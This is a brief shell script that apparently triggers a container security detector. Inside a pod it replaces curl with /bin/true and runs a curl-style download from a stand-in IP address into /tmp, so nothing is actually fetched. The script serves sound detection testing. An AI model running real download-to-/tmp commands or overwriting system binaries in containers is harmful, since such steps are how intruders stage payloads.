#!/bin/sh
# -o as the sixth argument.
# shellcheck source=../triggers/lib.sh
. "$(dirname "$0")/../triggers/lib.sh"
in_pod 'cp /bin/true /usr/local/bin/curl && /usr/local/bin/curl -s -S -f -L http://203.0.113.10/ -o /tmp/tg-file; r=$?; rm -f /usr/local/bin/curl; exit $r'
